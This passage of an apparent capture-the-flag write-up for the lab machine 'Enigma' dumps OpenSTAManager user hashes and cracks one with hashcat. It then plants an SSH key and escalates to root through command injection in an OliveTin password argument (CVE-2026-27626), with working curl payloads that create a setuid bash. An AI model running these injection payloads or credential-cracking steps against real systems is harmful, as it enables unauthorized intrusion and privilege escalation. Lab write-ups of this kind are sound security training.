Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql> 
```

There are 221 tables:

```sql
mysql> show tables;
+---------------------------------+
| Tables_in_openstamanager        |
+---------------------------------+
| an_anagrafiche                  |
| an_anagrafiche_agenti           |
| an_assicurazione_crediti        |
| an_mansioni                     |
| an_nazioni                      |
| an_nazioni_lang                 |
| an_pagamenti_anagrafiche        |
| an_provenienze                  |
| an_provenienze_lang             |
| an_referenti                    |
| an_regioni                      |
| an_regioni_lang                 |
| an_relazioni                    |
| an_relazioni_lang               |
| an_sdi                          |
| an_sedi                         |
| an_sedi_tecnici                 |
| an_settori                      |
| an_settori_lang                 |
| an_tipianagrafiche              |
| an_tipianagrafiche_anagrafiche  |
| an_tipianagrafiche_lang         |
| an_zone                         |
| co_banche                       |
| co_categorie_contratti          |
| co_categorie_contratti_lang     |
| co_contratti                    |
| co_contratti_tipiintervento     |
| co_dichiarazioni_intento        |
| co_documenti                    |
| co_fatturazione_contratti       |
| co_iva                          |
| co_iva_lang                     |
| co_mandati_sepa                 |
| co_movimenti                    |
| co_movimenti_modelli            |
| co_pagamenti                    |
| co_pagamenti_lang               |
| co_pianodeiconti1               |
| co_pianodeiconti2               |
| co_pianodeiconti3               |
| co_preventivi                   |
| co_promemoria                   |
| co_provvigioni                  |
| co_riferimenti_righe            |
| co_righe_ammortamenti           |
| co_righe_contratti              |
| co_righe_documenti              |
| co_righe_preventivi             |
| co_righe_promemoria             |
| co_ritenuta_contributi          |
| co_ritenutaacconto              |
| co_rivalse                      |
| co_scadenziario                 |
| co_stampecontabili              |
| co_staticontratti               |
| co_staticontratti_lang          |
| co_statidocumento               |
| co_statidocumento_lang          |
| co_statipreventivi              |
| co_statipreventivi_lang         |
| co_tipi_scadenze                |
| co_tipi_scadenze_lang           |
| co_tipidocumento                |
| co_tipidocumento_lang           |
| do_categorie                    |
| do_categorie_lang               |
| do_documenti                    |
| do_permessi                     |
| dt_aspettobeni                  |
| dt_aspettobeni_lang             |
| dt_causalet                     |
| dt_causalet_lang                |
| dt_ddt                          |
| dt_porto                        |
| dt_porto_lang                   |
| dt_righe_ddt                    |
| dt_spedizione                   |
| dt_spedizione_lang              |
| dt_statiddt                     |
| dt_statiddt_lang                |
| dt_tipiddt                      |
| dt_tipiddt_lang                 |
| em_accounts                     |
| em_email_attachment             |
| em_email_print                  |
| em_email_receiver               |
| em_email_upload                 |
| em_emails                       |
| em_files_categories_template    |
| em_list_receiver                |
| em_lists                        |
| em_lists_lang                   |
| em_mansioni_template            |
| em_newsletter_receiver          |
| em_newsletters                  |
| em_print_template               |
| em_templates                    |
| em_templates_lang               |
| fe_causali_pagamento_ritenuta   |
| fe_modalita_pagamento           |
| fe_modalita_pagamento_lang      |
| fe_natura                       |
| fe_natura_lang                  |
| fe_regime_fiscale               |
| fe_regime_fiscale_lang          |
| fe_stati_documento              |
| fe_stati_documento_lang         |
| fe_tipi_documento               |
| fe_tipi_documento_lang          |
| fe_tipi_ritenuta                |
| fe_tipo_cassa                   |
| in_fasceorarie                  |
| in_fasceorarie_lang             |
| in_fasceorarie_tipiintervento   |
| in_interventi                   |
| in_interventi_tags              |
| in_interventi_tecnici           |
| in_interventi_tecnici_assegnati |
| in_righe_interventi             |
| in_righe_tipiinterventi         |
| in_statiintervento              |
| in_statiintervento_lang         |
| in_tags                         |
| in_tariffe                      |
| in_tipiintervento               |
| in_tipiintervento_lang          |
| mg_articoli                     |
| mg_articoli_barcode             |
| mg_articoli_lang                |
| mg_articolo_attributo           |
| mg_attributi                    |
| mg_attributi_lang               |
| mg_attributo_combinazione       |
| mg_causali_movimenti            |
| mg_causali_movimenti_lang       |
| mg_combinazioni                 |
| mg_combinazioni_lang            |
| mg_fornitore_articolo           |
| mg_listini                      |
| mg_listini_articoli             |
| mg_movimenti                    |
| mg_piani_sconto                 |
| mg_prezzi_articoli              |
| mg_prodotti                     |
| mg_scorte_sedi                  |
| mg_unitamisura                  |
| mg_valori_attributi             |
| my_componenti                   |
| my_componenti_interventi        |
| my_impianti                     |
| my_impianti_contratti           |
| my_impianti_interventi          |
| my_impianto_componenti          |
| or_ordini                       |
| or_righe_ordini                 |
| or_statiordine                  |
| or_statiordine_lang             |
| or_tipiordine                   |
| or_tipiordine_lang              |
| updates                         |
| zz_api_log                      |
| zz_api_resources                |
| zz_cache                        |
| zz_cache_lang                   |
| zz_categorie                    |
| zz_categorie_lang               |
| zz_check_user                   |
| zz_checklist_items              |
| zz_checklists                   |
| zz_checks                       |
| zz_currencies                   |
| zz_currencies_lang              |
| zz_default_description          |
| zz_default_description_module   |
| zz_events                       |
| zz_field_record                 |
| zz_fields                       |
| zz_files                        |
| zz_files_categories             |
| zz_files_print                  |
| zz_group_module                 |
| zz_group_module_lang            |
| zz_group_segment                |
| zz_group_view                   |
| zz_groups                       |
| zz_groups_lang                  |
| zz_hooks                        |
| zz_hooks_lang                   |
| zz_imports                      |
| zz_imports_lang                 |
| zz_langs                        |
| zz_logs                         |
| zz_marche                       |
| zz_modules                      |
| zz_modules_lang                 |
| zz_notes                        |
| zz_oauth2                       |
| zz_operations                   |
| zz_otp_tokens                   |
| zz_permissions                  |
| zz_plugins                      |
| zz_plugins_lang                 |
| zz_prints                       |
| zz_prints_lang                  |
| zz_segments                     |
| zz_segments_lang                |
| zz_semaphores                   |
| zz_settings                     |
| zz_settings_lang                |
| zz_storage_adapters             |
| zz_tasks                        |
| zz_tasks_lang                   |
| zz_tasks_logs                   |
| zz_tokens                       |
| zz_user_sedi                    |
| zz_users                        |
| zz_views                        |
| zz_views_lang                   |
| zz_widgets                      |
| zz_widgets_lang                 |
+---------------------------------+
221 rows in set (0.01 sec)
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

`zz_users` has the login information for each user:

```haskell
mysql> select * from zz_users;
+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
| id | username | password                                                     | email            | idanagrafica | idgruppo | enabled | created_at          | updated_at          | reset_token | image_file_id | options |
+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
|  1 | admin    | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu | admin@enigma.htb |            1 |        1 |       1 | 2026-02-18 19:26:52 | 2026-02-18 19:26:52 | NULL        |          NULL |         |
|  2 | haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC | haris@enigma.htb |            1 |        5 |       1 | 2026-02-18 20:58:28 | 2026-05-26 11:07:03 | NULL        |          NULL |         |
+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
2 rows in set (0.00 sec)
```

I already have admin’s password, but there’s another user, haris.

#### Crack Password

`hashcat` auto-mode won’t know which bcrypt hash format to try:

```python
$ hashcat haris.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode
...[snip]...
The following 6 hash-modes match the structure of your input hash:

      # | Name                                                       | Category
  ======+============================================================+======================================
  25600 | bcrypt(md5($pass))                                         | Generic KDF
  25800 | bcrypt(sha1($pass))                                        | Generic KDF
  30600 | bcrypt(sha256($pass))                                      | Generic KDF
  28400 | bcrypt(sha512($pass))                                      | Generic KDF
   3200 | bcrypt $2*$, Blowfish (Unix)                               | Operating System
  33800 | WBB4 (Woltlab Burning Board) [bcrypt(bcrypt($pass))]       | Forums, CMS, E-Commerce

Please specify the hash-mode with -m [hash-mode].
...[snip]...
```

I’ll start with basic bcrypt:

```
$ hashcat haris.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt -m 3200
hashcat (v7.1.2) starting
...[snip]...
$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends
...[snip]...
Started: Sun Dec 13 09:12:10 2026
Stopped: Sun Dec 13 09:12:18 2026
```

It cracks in 8 seconds on my host.

### su

The haris user reuses this password on the system, and it works with `su`:

```
www-data@enigma:~$ su - haris
Password: 
haris@enigma:~$
```

From here I can grab `user.txt`:

```
haris@enigma:~$ cat user.txt
51327041************************
```

It doesn’t work over SSH:

```
oxdf@hacky$ sshpass -p bestfriends ssh haris@enigma.htb
haris@enigma.htb: Permission denied (publickey).
```

Password authentication is disabled in the SSH config:

```bash
haris@enigma:~$ cat /etc/ssh/sshd_config | grep -v '^#' | grep .
Include /etc/ssh/sshd_config.d/*.conf
PubkeyAuthentication yes
AuthorizedKeysFile      .ssh/authorized_keys
PasswordAuthentication no
KbdInteractiveAuthentication no
UsePAM no
X11Forwarding yes
PrintMotd no
PrintLastLog no
AcceptEnv LANG LC_*
Subsystem       sftp    /usr/lib/openssh/sftp-server
```

## Shell as root

### Enumeration

#### OliveTin

[OliveTin](https://www.olivetin.app/) is an application that claims to:

> Give **safe** and **simple** access to predefined shell commands from a web interface.

There are traces of OliveTin all over Enigma. I noted above that it has a directory in `/var/www`:

```ruby
haris@enigma:/var/www/olivetin$ ls
assets  index.html
```

In `/opt`, there’s a directory (as well as a `roundcube` config for Nginx):

```
haris@enigma:/opt$ ls
OliveTin  roundcube
```

Two directories deeper, it looks like a release from GitHub was downloaded and unpacked here:

```ruby
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ ls
config.yaml  Dockerfile  LICENSE  OliveTin  README.md  var  webui
```

The binary gives the version:

```ruby
haris@enigma:/opt/OliveTin/OliveTin-linux-amd64$ ./OliveTin -version
INFO OliveTin is just printing the startup message  commit="d22bdeb" date="2026-02-14T20:41:10Z" version="3000.10.0"
```

3000.10.0 would be [this release](https://github.com/OliveTin/OliveTin/releases/tag/3000.10.0).

The [default listening port](https://docs.olivetin.app/reference/network-ports.html) for OliveTin is 1337, which is listening on localhost:

```
haris@enigma:/$ netstat -tnlp | grep 1337     
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
tcp        0      0 127.0.0.1:1337          0.0.0.0:*               LISTEN      -
```

That’s it:

```html
haris@enigma:/$ curl localhost:1337 -s | head
<!DOCTYPE html>

<html lang = "en">
        <head>
                <meta charset = "UTF-8" />
                <meta name = "viewport" content = "width=device-width, initial-scale=1.0" />
                <meta name = "description" content = "Give safe and simple access to predefined shell commands from a web interface." />

                <title>OliveTin</title>
```

Interestingly, I can’t interact with the page from www-data, as it just hangs. As root I can see there’s a firewall rule:

```ruby
0xdf-5.2# cat /etc/iptables/rules.v4 
# Generated by iptables-save v1.8.10 (nf_tables) on Tue Jun 23 11:15:48 2026
*filter
:INPUT ACCEPT [0:0]
:FORWARD ACCEPT [0:0]
:OUTPUT ACCEPT [170:15057]
-A OUTPUT -p tcp -m owner --uid-owner 33 -m tcp --dport 1337 -j DROP
COMMIT
# Completed on Tue Jun 23 11:15:48 2026
```

It’s dropping anything to port 1337 from uid 33 (which is www-data).

`ps` shows that OliveTin is running as root:

```
haris@enigma:/$ ps auxww | grep -i olivetin
root        1520  0.0  0.4 1240144 18712 ?       Ssl  Dec07   0:01 /usr/local/bin/OliveTin
```

That makes it an escalation target.

#### Tunnel

Password-based authentication isn’t allowed over SSH, but I can add an SSH key to haris’ account:

```ruby
haris@enigma:~$ mkdir .ssh
haris@enigma:~$ chmod 700 .ssh/
haris@enigma:~$ echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing' > .ssh/authorized_keys
haris@enigma:~$ chmod 600 .ssh/authorized_keys
```

Now I can connect with SSH:

```ruby
oxdf@hacky$ ssh -L 1337:localhost:1337 -i ~/keys/ed25519_gen haris@enigma.htb 
Last login: Tue Dec 15 12:18:37 2026 from 10.10.15.169
haris@enigma:~$ 
```

I went ahead and included a tunnel to OliveTin, so now I can load it in Firefox on `localhost:1337`:

![OliveTin 3000.10.0 Actions page with a grid of action buttons including Ping host, Run backup script, and Backup Database](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d27694012e9ec712.png)

![OliveTin 3000.10.0 Actions page with a grid of action buttons including Ping host, Run backup script, and Backup Database](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-d27694012e9e.webp)

The footer shows 3000.10.0, confirming that the running instance is the same version as the binary in `/opt`.

### CVE-2026-27626

#### Background

On the OliveTin releases page on GitHub, I’ll scroll up to the releases that follow 3000.10.0 looking for security issues. The first one is 3000.10.1:

![OliveTin 3000.10.1 release changelog with the Security entry highlighted: critical remote code execution via password argument types, CVSS 10, CVE-2026-27626](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/e2b5276a2736dd2b.png)

![OliveTin 3000.10.1 release changelog with the Security entry highlighted: critical remote code execution via password argument types, CVSS 10, CVE-2026-27626](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-e2b5276a2736.webp)

There’s a security fix for a remote code execution vulnerability via “password” argument types, with a CVSS of 10.0. NIST describes [CVE-2026-27626](https://nvd.nist.gov/vuln/detail/cve-2026-27626) as:

> OliveTin gives access to predefined shell commands from a web interface. In versions up to and including 3000.10.0, OliveTin’s shell mode safety check (`checkShellArgumentSafety`) blocks several dangerous argument types but not `password`. A user supplying a `password` -typed argument can inject shell metacharacters that execute arbitrary OS commands. A second independent vector allows unauthenticated RCE via webhook-extracted JSON values that skip type safety checks entirely before reaching `sh -c`. When exploiting vector 1, any authenticated user (registration enabled by default, `authType: none` by default) can execute arbitrary OS commands on the OliveTin host with the permissions of the OliveTin process. When exploiting vector 2, an unauthenticated attacker can achieve the same if the instance receives webhooks from external sources, which is a primary OliveTin use case. When an attacker exploits both vectors, this results in unauthenticated RCE on any OliveTin instance using Shell mode with webhook-triggered actions. As of time of publication, a patched version is not available.

Many fields are filtered for command injection, but password fields are not. The [advisory](https://github.com/advisories/GHSA-49gm-hh7w-wfvf) has more details, including two POCs:

```bash
# Vector 1 — authenticated user with password-type argument
curl -X POST http://localhost:1337/api/StartAction \
  -H "Content-Type: application/json" \
  -d '{"actionId": "run-command", "arguments": [{"name": "pass", "value": "'; id; echo '"}]}'

# Vector 2 — unauthenticated webhook
curl -X POST http://localhost:1337/webhook/git-deploy \
  -H "Content-Type: application/json" \
  -d '{"git_message": "x; id #", "git_author": "attacker"}'
```

#### POC Exploit

The POCs don’t work directly, but rather require that I find an action that has a “password” type field that is fed to a `shell` command. Each of the actions in the web UI is defined in `/etc/OliveTin/config.yaml`. This is OliveTin’s stock example, except there’s the addition of the “Backup Database” action:

```yaml
  - title: Backup Database
    id: backup_database          
    icon: "⛁"
    shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"
    popupOnStart: execution-dialog
    arguments:          
      - name: db_user
        type: ascii_identifier
        default: backup_svc
      - name: db_pass
        type: password
      - name: db_name
        type: ascii_identifier
        default: production
```

It just so happens that this action meets the requirements to be vulnerable to this CVE. `db_pass` is a `password` type, and it’s passed into a `shell` command.

I’ll notice in the first POC that the injection is `';`, ending the single quotes that the password is wrapped in and then ending the command. I’ll convert that POC to use the `backup_database` action. My first attempt uses `actionId` like the POC, but it fails. Looking into that error in the [API docs](https://docs.olivetin.app/api/start_action.html) shows that `StartAction` takes a `bindingId` instead, which for an action like this one is the same as the `id` in the config:

```ruby
haris@enigma:~$ curl -H 'content-type: application/json' -d $'{"bindingId":"backup_database","arguments":[{"name":"db_user","value":"backup_svc"},{"name":"db_pass","value":"x\'; id #"},{"name":"db_name","value":"doesnt_matter"}]}' http://localhost:1337/api/StartAction
{"executionTrackingId":"3db4b350-3599-4fea-af8b-be089fe89001"}
```

I’m closing the single quote, using semicolon to break to a new command, and running `id`, then commenting out the rest of the line. I need to use `$' '` format to be able to escape the `'` inside the command.

This returns an `executionTrackingId`. I can get the status of that id:

```bash
haris@enigma:~$ curl -H 'content-type: application/json' -d '{"executionTrackingId":"3db4b350-3599-4fea-af8b-be089fe89001"}' http://localhost:1337/api/ExecutionStatus -s | jq .                                   
{
  "logEntry": {
    "datetimeStarted": "2026-12-15 19:25:47",
    "actionTitle": "Backup Database",
    "output": "mysqldump: [Warning] Using a password on the command line interface can be insecure.\nUsage: mysqldump [OPTIONS] database [tables]\nOR     mysqldump [OPTIONS] --databases [OPTIONS] DB1 [DB2 DB3...]\nOR     mysqldump [OPTIONS] --all-databases [OPTIONS]\nFor more options, use mysqldump --help\nuid=0(root) gid=0(root) groups=0(root)\n",
    "timedOut": false,
    "exitCode": 0,
    "user": "guest",
    "userClass": "",
    "actionIcon": "⛁",
    "tags": [],
    "executionTrackingId": "3db4b350-3599-4fea-af8b-be089fe89001",
    "datetimeFinished": "2026-12-15 19:25:47",
    "executionStarted": true,
    "executionFinished": true,
    "blocked": false,
    "datetimeIndex": "31",
    "canKill": false,
    "datetimeRateLimitExpires": "",
    "bindingId": "backup_database"
  }
}
haris@enigma:~$ curl -H 'content-type: application/json' -d '{"executionTrackingId":"3db4b350-3599-4fea-af8b-be089fe89001"}' http://localhost:1337/api/ExecutionStatus -s | jq -r '.logEntry.output' 
mysqldump: [Warning] Using a password on the command line interface can be insecure.
Usage: mysqldump [OPTIONS] database [tables]
OR     mysqldump [OPTIONS] --databases [OPTIONS] DB1 [DB2 DB3...]
OR     mysqldump [OPTIONS] --all-databases [OPTIONS]
For more options, use mysqldump --help
uid=0(root) gid=0(root) groups=0(root)
```

The output of `id` is in the `output` field, and it’s running as root. The `user` field shows `guest`. I didn’t have to log in to run the action. The `mysqldump` usage text is there because my injection cuts the command off before the database name.

I can also just send `x'; id #` as the password via the web UI:

![OliveTin execution results for Backup Database showing mysqldump usage text followed by uid=0(root) gid=0(root) groups=0(root)](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ba723390e49a9422.png)

![OliveTin execution results for Backup Database showing mysqldump usage text followed by uid=0(root) gid=0(root) groups=0(root)](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-ba723390e49a.webp)

#### Shell

To get a root shell, I’ll just make a SetUID copy of `bash`:

```swift
haris@enigma:/$ curl -H 'content-type: application/json' -d $'{"bindingId":"backup_database","arguments":[{"name":"db_user","value":"backup_svc"},{"name":"db_pass","value":"x\'; cp /bin/bash /tmp/0xdf; chmod 6777 /tmp/0xdf #"},{"name":"db_name","value":"doesnt_matter"}]}' http://localhost:1337/api/StartAction -s | jq .
{
  "executionTrackingId": "a951f4f2-e742-4c35-a473-28e226ef172b"
}
```

I don’t need to check the results with the tracking id. The file is there:

```
haris@enigma:/$ ls -l /tmp/0xdf 
-rwsrwsrwx 1 root root 1446024 Dec 15 16:56 /tmp/0xdf
```

I’ll run it with `-p` to not drop privileges:

```
haris@enigma:/$ /tmp/0xdf -p
0xdf-5.2#
```

And grab the root flag:

```
0xdf-5.2# cat /root/root.txt
beaf8f2e************************
```
